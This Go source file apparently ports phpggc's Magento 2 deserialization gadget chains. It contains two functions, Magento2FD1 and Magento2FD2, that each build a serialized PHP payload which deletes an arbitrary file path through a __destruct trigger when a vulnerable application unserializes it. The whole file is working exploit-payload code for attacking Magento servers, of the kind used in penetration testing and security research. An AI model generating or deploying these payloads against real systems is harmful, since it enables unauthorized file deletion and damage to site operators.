package php

// This file ports the gadget chains in phpggc/gadgetchains/Magento2/.
// Each function returns bytes byte-identical to phpggc's CLI output for
// the same chain id and parameters. See README.md for the catalog.

// Magento2FD1 builds the Magento2 (all versions) FileDelete chain by
// ambionics: RemoteStorage Plugin Image -> Filesystem Directory Write
// -> Driver File. The tmpFiles array entry at index 0 holds the path
// to delete on __destruct. Vector: __destruct.
func Magento2FD1(remotePath string) []byte {
	return Dump(Object(
		"Magento\\RemoteStorage\\Plugin\\Image",
		Pub("tmpDirectoryWrite", Object(
			"Magento\\Framework\\Filesystem\\Directory\\Write",
			Pub("driver", Object("Magento\\Framework\\Filesystem\\Driver\\File")),
		)),
		Pub("tmpFiles", ArrayOf(Entry(Int(0), Str(remotePath)))),
	))
}

// Magento2FD2 builds the Magento2 (all versions) FileDelete chain by
// ambionics: RemoteStorage Model TmpFileCopier. Note the tmpFiles
// indexed at i:1 (not i:0) per the chain author's choice. Vector:
// __destruct.
func Magento2FD2(remotePath string) []byte {
	return Dump(Object(
		"Magento\\RemoteStorage\\Model\\TmpFileCopier",
		Pub("tmpFiles", ArrayOf(Entry(Int(1), Str(remotePath)))),
		Pub("tmpDirectoryWrite", Object(
			"Magento\\RemoteStorage\\Model\\Filesystem\\Directory\\Write",
			Pub("driver", Object("Magento\\Framework\\Filesystem\\Driver\\File")),
		)),
	))
}
